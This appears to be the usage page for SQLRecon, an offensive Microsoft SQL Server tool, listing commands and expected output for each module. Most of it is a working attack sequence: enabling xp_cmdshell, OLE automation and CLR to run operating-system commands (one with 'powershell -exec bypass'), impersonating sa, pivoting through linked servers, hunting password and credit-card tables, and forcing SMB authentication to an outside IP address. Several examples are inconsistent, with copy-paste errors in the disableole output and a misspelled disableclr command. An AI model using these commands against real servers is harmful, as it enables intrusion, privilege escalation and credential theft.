# Examples

## Authenticating using Windows credentials
`SQLRecon.exe -a windows -s sql01 -d master -m whoami`

Expected output:
```
[+] Logged in as: 

LAB\skawa
```

## Authenticating using Local credentials
`SQLRecon.exe -a local -s sql01 -d master -u sa -p Password123 -m whoami`

Expected output:
```
[+] Logged in as: 

sa
```

## Authenticating using Azure AD credentials
`SQLRecon.exe -a azure -s azure.domain.com -d master -r domain.com -u skawa -p Password123 -m whoami`

Expected output:
```
[+] Logged in as: 

skawa@domain.com
```


## Using Standard Modules

**query**

`SQLRecon.exe -a windows -s sql01 -d master -m query -o "SELECT @@SERVERNAME;"`

Expected output:
```
[+] Executing: SELECT @@SERVERNAME;

SQL01
```



**whoami**

`SQLRecon.exe -a windows -s sql01 -d master -m whoami`

Expected output:
```
[+] Logged in as: 

LAB\skawa
```

**mapped**

`SQLRecon.exe -a windows -s sql01 -d master -m mapped`

Expected output:
```
[+] Mapped to the user: 

guest
```

**roles**

`SQLRecon.exe -a windows -s sql01 -d master -m roles`

Expected output:
```
[+] Enumerating roles: 

[+] User is a member of public role
[!] User is NOT a member of sysadmin role
```

**databases**

`SQLRecon.exe -a windows -s sql02 -d master -m databases`

Expected output:
```
[+] Databases: 

master
tempdb
model
msdb
credit-cards
```

**search**

Ensure that you set the database parameter (-d) to the database you want to search.

`SQLRecon.exe -a windows -s sql01 -d cc -m search -o pass`

Expected output:
```
[+] Searching for columns containing pass in cc

Table name: users
Column name: passwords
```

**smb**

`SQLRecon.exe -a windows -s sql01 -d master -m smb -o \\192.168.40.12\tmp`

Expected output:
```
[+] Sending SMB Request to: \\192.168.40.12\tmp
```

**enablexp**

`SQLRecon.exe -a local -s sql02 -d master -u sa -p Password123 -m enablexp`

Expected output:
```
[+] Enabling xp_cmdshell on: sql02

[+] Successfully enabled xp_cmdshell.
```

**xpcmd**

`SQLRecon.exe -a local -s sql02 -d master -u sa -p Password123 -m xpcmd -o whoami`

Expected output:
```
[+] Executing whoami on sql02

nt service\mssqlserver
```

**disablexp**

`SQLRecon.exe -a local -s sql02 -d master -u sa -p Password123 -m disablexp`

Expected output:
```
[+] Disabling xp_cmdshell on: sql02

[+] Successfully disabled xp_cmdshell.
```

**enableole**

`SQLRecon.exe -a local -s sql02 -d master -u sa -p Password123 -m enableole`

Expected output:
```
[+] Enabling Ole Automation Procedures on: sql02

[+] Successfully enabled OLE Automation Procedures.
```

**olecmd**

`SQLRecon.exe -a local -s sql02 -d master -u sa -p Password123 -m olecmd -o "powershell -exec bypass -nop echo 1 > c:\temp\ole.txt"`

Expected output:
```
[+] Executing notepad.exe on sql02

[+] Successfully executed command.
```

**disableole**

`SQLRecon.exe -a local -s sql02 -d master -u sa -p Password123 -m disableole`

Expected output:
```
SQLRecon.exe -a local -s sql02 -d master -u sa -p Password123 -m olecmd -o "powershell -exec bypass -nop echo 1 > c:\temp\ole.txt"

[+] Executing notepad.exe on sql02

[+] Successfully executed command.
```

**enableclr**

`SQLRecon.exe -a local -s sql01 -d master -u sa -p Password123 -m enableclr`

Expected output:
```
[+] Enabling CLR integration on: sql01

[+] Successfully enabled CLR integration.
```

**disableclr**

`SQLRecon.exe -a local -s sql01 -d master -u sa -p Password123 -m disablecl`

Expected output:
```
[+] Disabling CLR integration on: sql01

[+] Successfully disabled CLR integration.
```

**impersonate**

`SQLRecon.exe -a local -s sql01 -d master -u map -p Password123 -m impersonate`

Expected output:
```
[+] Enumerating accounts that can be impersonated: 

sa
```

**links**

`SQLRecon.exe -a windows -s sql01 -d master -m links`

Expected output:
```
[+] Additional Links: 

SQL01
SQL02
SQL03
```

## Using Impersonation Modules

**iquery**

`SQLRecon.exe -a local -s sql01 -d master -u map -p Password123 -m iquery -i sa -o "SELECT SYSTEM_USER;"`

Expected output:
```
[+] Executing SELECT SYSTEM_USER; as sa on sql01

sa
```

**ienablexp**

`SQLRecon.exe -a local -s sql01 -d master -u map -p Password123 -m ienablexp -i sa`

Expected output:
```
[+] Enabling xp_cmdshell as sa on sql01

[+] Successfully enabled xp_cmdshell.
```

**ixpcmd**

`SQLRecon.exe -a local -s sql01 -d master -u map -p Password123 -m ixpcmd -i sa -o date`

Expected output:
```
[+] Executing date as sa on sql01

The current date is: Wed 05/26/2021 
```

**idisablexp**

`SQLRecon.exe -a local -s sql01 -d master -u map -p Password123 -m idisablexp -i sa`

Expected output:
```
[+] Disabling xp_cmdshell as sa on sql01

[+] Successfully disabled xp_cmdshell.
```

**ienableole**

`SQLRecon.exe -a local -s sql01 -d master -u map -p Password123 -m ienableole -i sa`

Expected output:
```
[+] Enabling Ole Automation Procedures as sa on sql01

[+] Successfully enabled OLE Automation Procedures.
```

**iolecmd**

`SQLRecon.exe -a local -s sql01 -d master -u map -p Password123 -m iolecmd -i sa -o mspaint.exe`

Expected output:
```
[+] Executing mspaint.exe as sa on sql01

[+] Successfully executed command.
```

**idisableole**

`SQLRecon.exe -a local -s sql01 -d master -u map -p Password123 -m idisableole -i sa`

Expected output:
```
[+] Disabling Ole Automation Procedures as sa on sql01

[+] Successfully disabled OLE Automation Procedures.
```

## Using Linked SQL Server Modules
**lquery**

`SQLRecon.exe -a local -s sql01 -d master -u sa -p Password123 -m lquery -l SQL02 -o "SELECT @@SERVERNAME;"`

Expected output:
```
[+] Executing SELECT @@SERVERNAME; on SQL02 via sql01

SQL02
```

**lwhoami**

`SQLRecon.exe -a windows -s sql01 -d master -m lwhoami -l SQL02`

Expected output:
```
[+] Executing 'SELECT SYSTEM_USER' on SQL02 via sql01

[+] Logged in as:

sa
```
**lroles**

`SQLRecon.exe -a windows -s sql01 -d master -m lroles -l SQL02`

Expected output:
```
[+] Enumerating roles on SQL02 via sql01

[+] User is a member of public role
[+] User is a member of sysadmin role
```

**ldatabases**

`SQLRecon.exe -a windows -s sql01 -d master -m ldatabases -l SQL02`

Expected output:
```
[+] Databases on SQL02 via sql01

name |
-------
master |
tempdb |
model |
msdb |
SuperSecretDB |
```

**ltables**

`SQLRecon.exe -a windows -s sql01 -d master -m ltables -o SuperSecretDB -l SQL02`

Expected output:
```
[+] Tables in database master on SQL02 via sql01

TABLE_CATALOG | TABLE_SCHEMA | TABLE_NAME | TABLE_TYPE |
---------------------------------------------------------
SuperSecretDB | dbo | CreditCards | BASE TABLE |
```

**lsmb**

`SQLRecon.exe -a windows -s sql01 -d master -m lsmb -o \\192.168.0.48\test -l SQL02`

Expected output:
```
[+] Sending SMB Request from SQL02 to \\192.168.0.48\test via sql01
```